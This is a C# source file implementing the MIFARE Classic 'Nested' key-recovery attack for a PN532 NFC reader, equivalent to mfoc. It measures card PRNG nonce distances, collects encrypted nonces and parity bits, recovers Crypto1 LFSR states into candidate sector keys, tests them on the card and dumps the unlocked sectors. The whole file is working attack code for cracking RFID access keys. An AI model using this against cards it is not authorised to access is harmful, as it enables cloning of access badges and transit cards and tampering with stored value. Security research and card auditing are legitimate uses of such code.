using Crapto1Sharp;
using PN532.Contracts;
using PN532.Core.Cards;

namespace PN532.Modules.Reader;

/// <summary>Pure C# MIFARE Classic Nested attack (equivalent to mfoc) using Crapto1Sharp.</summary>
internal static class NestedAttack
{
    public readonly record struct NestedProbe(uint NtRef, uint NtEnc, bool Par0, bool Par1, bool Par2);

    public static bool ValidatePrngNonce(uint nonce) =>
        nonce != 0 && Crypto1.PrngSuccessor(nonce >> 16, 16) == nonce;

    public static bool ValidNonce(uint nt, uint ntEnc, uint ks1, bool p0, bool p1, bool p2) =>
        Crypto1.OddParity8((byte)(nt >> 24)) == ((p0 ? 1 : 0) ^ Crypto1.OddParity8((byte)(ntEnc >> 24)) ^ ((int)(ks1 >> 16) & 1))
        && Crypto1.OddParity8((byte)(nt >> 16)) == ((p1 ? 1 : 0) ^ Crypto1.OddParity8((byte)(ntEnc >> 16)) ^ ((int)(ks1 >> 8) & 1))
        && Crypto1.OddParity8((byte)(nt >> 8)) == ((p2 ? 1 : 0) ^ Crypto1.OddParity8((byte)(ntEnc >> 8)) ^ ((int)ks1 & 1));

    public static IReadOnlyList<ulong> RecoverCandidates(
        uint uid32,
        IReadOnlyList<NestedProbe> probes,
        int medianDistance,
        int tolerance = 20,
        CancellationToken cancel = default)
    {
        var counts = new Dictionary<ulong, int>();
        var gate = new object();
        var minDistance = Math.Max(2, (medianDistance - tolerance) & ~1);
        var maxDistance = medianDistance + tolerance;

        var tasks = new List<(NestedProbe Probe, int Distance)>(probes.Count * ((maxDistance - minDistance) / 2 + 1));
        foreach (var probe in probes)
        {
            for (var d = minDistance; d <= maxDistance; d += 2)
                tasks.Add((probe, d));
        }

        Parallel.ForEach(
            tasks,
            new ParallelOptions { CancellationToken = cancel },
            () => new Dictionary<ulong, int>(),
            (item, _, local) =>
            {
                var ntProbe = Crypto1.PrngSuccessor(item.Probe.NtRef, item.Distance);
                var ks1 = item.Probe.NtEnc ^ ntProbe;
                if (ValidNonce(ntProbe, item.Probe.NtEnc, ks1, item.Probe.Par0, item.Probe.Par1, item.Probe.Par2))
                {
                    foreach (var state in Crapto1.LfsrRecovery32(ks1, ntProbe ^ uid32))
                    {
                        var rolled = state;
                        Crapto1.LfsrRollbackWord(ref rolled, ntProbe ^ uid32, false);
                        var key = rolled.Lfsr;
                        local[key] = local.TryGetValue(key, out var existing) ? existing + 1 : 1;
                    }
                }

                return local;
            },
            local =>
            {
                if (local.Count == 0)
                    return;
                lock (gate)
                {
                    foreach (var (key, count) in local)
                        counts[key] = counts.TryGetValue(key, out var existing) ? existing + count : count;
                }
            });

        return [.. counts.OrderByDescending(kv => kv.Value).Select(kv => kv.Key)];
    }

    public static (int Median, int Spread)? MeasureDistance(
        Pn532 chip,
        int knownBlock,
        bool knownKeyB,
        ulong knownKey48,
        uint uid32,
        int sampleCount = 10,
        CancellationToken cancel = default)
    {
        var distances = new List<int>(sampleCount);
        Span<byte> auth = [(byte)(knownKeyB ? 0x61 : 0x60), (byte)knownBlock, 0, 0];
        Pn532.AppendCrcA(auth, 2);

        Span<byte> arEnc = stackalloc byte[8];
        Span<byte> arEncPar = stackalloc byte[8];
        Span<byte> authEnc = stackalloc byte[4];
        Span<byte> authEncPar = stackalloc byte[4];
        Span<byte> rx = stackalloc byte[16];
        Span<byte> rxPar = stackalloc byte[16];

        try
        {
            chip.SetAutoCrc(false);
            var ntReply = chip.InCommunicateThru(auth);
            if (ntReply.Length < 5 || (ntReply[0] & 0x3F) != 0)
                throw new DeviceException("Nested 测距获取明文随机数失败。");

            var nt = ReadBeUInt32(ntReply.AsSpan(1, 4));
            var pcs = new Crypto1State(knownKey48);
            Crypto1.Crypto1Word(ref pcs, nt ^ uid32, false);

            nt = CompleteReaderAuth(chip, ref pcs, nt, arEnc, arEncPar, rx, rxPar);

            chip.SetAutoParity(false);
            for (var m = 0; m < sampleCount; m++)
            {
                cancel.ThrowIfCancellationRequested();
                for (var i = 0; i < 4; i++)
                {
                    authEnc[i] = (byte)(Crypto1.Crypto1Byte(ref pcs, 0x00, false) ^ auth[i]);
                    authEncPar[i] = (byte)(Crypto1.Filter(pcs.Odd) ^ Crypto1.OddParity8(auth[i]));
                }

                var bits = chip.TransceiveRawBits(authEnc, 32, authEncPar, rx, rxPar);
                if (bits < 32)
                    throw new DeviceException("Nested 测距读取嵌套随机数失败。");

                var ntEnc = ReadBeUInt32(rx);
                pcs = new Crypto1State(knownKey48);
                var ntLast = ntEnc ^ Crypto1.Crypto1Word(ref pcs, ntEnc ^ uid32, true);
                if (!ValidatePrngNonce(ntLast))
                    return null;

                distances.Add((int)Crapto1.NonceDistance(nt, ntLast));
                nt = CompleteReaderAuth(chip, ref pcs, ntLast, arEnc, arEncPar, rx, rxPar);
            }
        }
        finally
        {
            chip.RestoreNormalFraming();
        }

        distances.Sort();
        var mid = distances.Count / 2;
        var median = distances.Count % 2 == 1 ? distances[mid] : distances[mid - 1];
        var spread = Math.Max(0, (distances[^1] - distances[0] + 1) / 2);
        return (median, spread);
    }

    public static NestedProbe CollectProbe(
        Pn532 chip,
        int knownBlock,
        bool knownKeyB,
        ulong knownKey48,
        int targetBlock,
        bool targetKeyB,
        uint uid32)
    {
        Span<byte> knownAuth = [(byte)(knownKeyB ? 0x61 : 0x60), (byte)knownBlock, 0, 0];
        Pn532.AppendCrcA(knownAuth, 2);

        Span<byte> targetAuth = [(byte)(targetKeyB ? 0x61 : 0x60), (byte)targetBlock, 0, 0];
        Pn532.AppendCrcA(targetAuth, 2);

        Span<byte> arEnc = stackalloc byte[8];
        Span<byte> arEncPar = stackalloc byte[8];
        Span<byte> authEnc = stackalloc byte[4];
        Span<byte> authEncPar = stackalloc byte[4];
        Span<byte> rx = stackalloc byte[16];
        Span<byte> rxPar = stackalloc byte[16];

        try
        {
            chip.SetAutoCrc(false);
            var ntReply = chip.InCommunicateThru(knownAuth);
            if (ntReply.Length < 5 || (ntReply[0] & 0x3F) != 0)
                throw new DeviceException("Nested 采集获取明文随机数失败。");

            var nt = ReadBeUInt32(ntReply.AsSpan(1, 4));
            var pcs = new Crypto1State(knownKey48);
            Crypto1.Crypto1Word(ref pcs, nt ^ uid32, false);

            var ntRef = CompleteReaderAuth(chip, ref pcs, nt, arEnc, arEncPar, rx, rxPar);

            for (var i = 0; i < 4; i++)
            {
                authEnc[i] = (byte)(Crypto1.Crypto1Byte(ref pcs, 0x00, false) ^ targetAuth[i]);
                authEncPar[i] = (byte)(Crypto1.Filter(pcs.Odd) ^ Crypto1.OddParity8(targetAuth[i]));
            }

            var bits = chip.TransceiveRawBits(authEnc, 32, authEncPar, rx, rxPar);
            if (bits < 32)
                throw new DeviceException("Nested 采集目标扇区随机数失败。");

            var ntEnc = ReadBeUInt32(rx);
            return new NestedProbe(
                ntRef,
                ntEnc,
                Crypto1.OddParity8(rx[0]) != rxPar[0],
                Crypto1.OddParity8(rx[1]) != rxPar[1],
                Crypto1.OddParity8(rx[2]) != rxPar[2]);
        }
        finally
        {
            chip.RestoreNormalFraming();
        }
    }

    public static CardReadResult Run(
        Pn532 chip,
        CardReadResult initial,
        IList<byte[]> knownKeys,
        IProgress<DeviceProgress>? progress,
        CancellationToken cancel)
    {
        var card = initial.Target;
        var uid32 = ReadBeUInt32(card.Uid.TakeLast(4).ToArray());
        if (!TryFindKnownSector(initial.Image, out var knownBlock, out var knownKeyB, out var knownKey48))
            return initial;

        if (chip.SelectCard() is null)
            return initial with { Problem = "卡片已移开，Nested 解卡中止。" };

        progress?.Report(new(0, initial.IncompleteSectors.Count, "Nested 探测 PRNG 距离…"));
        var measured = MeasureDistance(chip, knownBlock, knownKeyB, knownKey48, uid32, cancel: cancel);
        if (measured is not var (distance, spread))
            return initial with { EncryptionState = CardEncryptionState.HardnestedRequired };

        var discoveredKeys = new List<byte[]>();
        var cardSelected = false;
        var recoveredAny = false;
        var done = 0;
        foreach (var sector in initial.IncompleteSectors)
        {
            cancel.ThrowIfCancellationRequested();
            progress?.Report(new(done++, initial.IncompleteSectors.Count, $"Nested 破解扇区 {sector}…"));
            var trailerBlock = CardLayout.TrailerBlock(sector);
            var trailer = initial.Image.GetBlock(trailerBlock);
            var needKeyA = !HasCompleteKey(trailer.AsSpan(0, 6));
            var needKeyB = !HasCompleteKey(trailer.AsSpan(10, 6));

            if (needKeyA)
            {
                var keyA = TryAuthenticateWithKnown(chip, card, trailerBlock, false, discoveredKeys, ref cardSelected, cancel);
                if (keyA is null)
                {
                    keyA = RecoverSectorKey(chip, card, knownBlock, knownKeyB, knownKey48, trailerBlock, false, uid32, distance, spread, cancel);
                    cardSelected = keyA is not null;
                }

                if (keyA is not null)
                {
                    AddUniqueKey(discoveredKeys, keyA);
                    recoveredAny = true;

                    if (needKeyB)
                    {
                        var trailerBytes = chip.ReadBlock(trailerBlock);
                        if (trailerBytes is null)
                        {
                            cardSelected = false;
                        }
                        else if (CardReader.KeyBReadable(trailerBytes))
                        {
                            AddUniqueKey(discoveredKeys, trailerBytes[10..16]);
                            needKeyB = false;
                        }
                    }
                }
            }

            if (needKeyB)
            {
                var keyB = TryAuthenticateWithKnown(chip, card, trailerBlock, true, discoveredKeys, ref cardSelected, cancel);
                if (keyB is null)
                {
                    keyB = RecoverSectorKey(chip, card, knownBlock, knownKeyB, knownKey48, trailerBlock, true, uid32, distance, spread, cancel);
                    cardSelected = keyB is not null;
                }

                if (keyB is not null)
                {
                    AddUniqueKey(discoveredKeys, keyB);
                    recoveredAny = true;
                }
            }
        }

        if (!recoveredAny)
            return initial;

        var refreshed = chip.SelectCard();
        if (refreshed is null)
            return initial with { Problem = "密钥已解出，但卡片已移开，无法读取剩余扇区。" };

        var prioritized = new List<byte[]>(discoveredKeys.Count + knownKeys.Count);
        prioritized.AddRange(discoveredKeys);
        prioritized.AddRange(knownKeys);
        return new CardReader(chip, refreshed, prioritized, cancel).ReadSectors(initial.Image, initial.IncompleteSectors, progress);
    }

    private static byte[]? RecoverSectorKey(
        Pn532 chip,
        CardTarget card,
        int knownBlock,
        bool knownKeyB,
        ulong knownKey48,
        int targetBlock,
        bool targetKeyB,
        uint uid32,
        int distance,
        int spread,
        CancellationToken cancel)
    {
        var probes = new List<NestedProbe>(3);
        for (var i = 0; i < 3; i++)
        {
            cancel.ThrowIfCancellationRequested();
            if (chip.SelectCard() is null)
                return null;
            probes.Add(CollectProbe(chip, knownBlock, knownKeyB, knownKey48, targetBlock, targetKeyB, uid32));
        }

        var narrow = Math.Clamp(spread + 2, 4, 8);
        var tried = new HashSet<ulong>();
        var match = VerifyCandidates(chip, card, targetBlock, targetKeyB, RecoverCandidates(uid32, probes, distance, narrow, cancel), tried, cancel);
        if (match is not null)
            return match;

        var wide = Math.Max(20, spread + 8);
        if (wide <= narrow)
            return null;

        return VerifyCandidates(chip, card, targetBlock, targetKeyB, RecoverCandidates(uid32, probes, distance, wide, cancel), tried, cancel);
    }

    private static byte[]? VerifyCandidates(
        Pn532 chip,
        CardTarget card,
        int targetBlock,
        bool targetKeyB,
        IReadOnlyList<ulong> candidates,
        HashSet<ulong> tried,
        CancellationToken cancel)
    {
        var selected = false;
        foreach (var candidate in candidates.Take(256))
        {
            cancel.ThrowIfCancellationRequested();
            if (!tried.Add(candidate))
                continue;
            var keyBytes = KeyToBytes(candidate);
            if (!selected && chip.SelectCard() is null)
                return null;
            if (chip.Authenticate(targetBlock, targetKeyB, keyBytes, card))
                return keyBytes;
            selected = false;
        }

        return null;
    }

    private static byte[]? TryAuthenticateWithKnown(
        Pn532 chip,
        CardTarget card,
        int block,
        bool keyB,
        IReadOnlyList<byte[]> keys,
        ref bool selected,
        CancellationToken cancel)
    {
        foreach (var key in keys)
        {
            cancel.ThrowIfCancellationRequested();
            if (!selected && chip.SelectCard() is null)
                return null;
            selected = chip.Authenticate(block, keyB, key, card);
            if (selected)
                return key;
        }

        return null;
    }

    private static void AddUniqueKey(List<byte[]> list, byte[] key)
    {
        foreach (var existing in list)
        {
            if (existing.AsSpan().SequenceEqual(key))
                return;
        }

        list.Add(key);
    }

    private static uint CompleteReaderAuth(
        Pn532 chip,
        ref Crypto1State pcs,
        uint nt,
        Span<byte> arEnc,
        Span<byte> arEncPar,
        Span<byte> rx,
        Span<byte> rxPar)
    {
        for (var i = 0; i < 4; i++)
        {
            arEnc[i] = Crypto1.Crypto1Byte(ref pcs, 0x00, false);
            arEncPar[i] = (byte)(Crypto1.Filter(pcs.Odd) ^ 1);
        }

        nt = Crypto1.PrngSuccessor(nt, 32);
        for (var i = 4; i < 8; i++)
        {
            nt = Crypto1.PrngSuccessor(nt, 8);
            var plain = (byte)(nt & 0xFF);
            arEnc[i] = (byte)(Crypto1.Crypto1Byte(ref pcs, 0x00, false) ^ plain);
            arEncPar[i] = (byte)(Crypto1.Filter(pcs.Odd) ^ Crypto1.OddParity8(plain));
        }

        chip.SetAutoParity(false);
        var bits = chip.TransceiveRawBits(arEnc, 64, arEncPar, rx, rxPar);
        if (bits != 32)
            throw new DeviceException("Nested 认证应答长度错误。");

        var expectedAt = Crypto1.PrngSuccessor(nt, 32);
        var actualAt = Crypto1.Crypto1Word(ref pcs, 0x00, false) ^ ReadBeUInt32(rx);
        if (actualAt != expectedAt)
            throw new DeviceException("Nested 认证标签校验失败。");

        return expectedAt;
    }

    internal static bool TryFindKnownSector(CardImage image, out int block, out bool keyB, out ulong key48)
    {
        for (var sector = 0; sector < image.Layout.SectorCount; sector++)
        {
            var trailerBlock = CardLayout.TrailerBlock(sector);
            var trailer = image.GetBlock(trailerBlock);
            if (TryReadKey48(trailer.AsSpan(0, 6), out key48))
            {
                block = trailerBlock;
                keyB = false;
                return true;
            }

            if (TryReadKey48(trailer.AsSpan(10, 6), out key48))
            {
                block = trailerBlock;
                keyB = true;
                return true;
            }
        }

        block = 0;
        keyB = false;
        key48 = 0;
        return false;
    }

    internal static bool HasCompleteKey(ReadOnlySpan<byte?> slice)
    {
        for (var i = 0; i < 6; i++)
        {
            if (!slice[i].HasValue)
                return false;
        }

        return true;
    }

    private static bool TryReadKey48(ReadOnlySpan<byte?> slice, out ulong key48)
    {
        key48 = 0;
        for (var i = 0; i < 6; i++)
        {
            if (!slice[i].HasValue)
                return false;
            key48 = (key48 << 8) | slice[i]!.Value;
        }

        return true;
    }

    internal static byte[] KeyToBytes(ulong key48) =>
    [
        (byte)(key48 >> 40),
        (byte)(key48 >> 32),
        (byte)(key48 >> 24),
        (byte)(key48 >> 16),
        (byte)(key48 >> 8),
        (byte)key48,
    ];

    internal static uint ReadBeUInt32(ReadOnlySpan<byte> bytes) =>
        ((uint)bytes[0] << 24) | ((uint)bytes[1] << 16) | ((uint)bytes[2] << 8) | bytes[3];
}
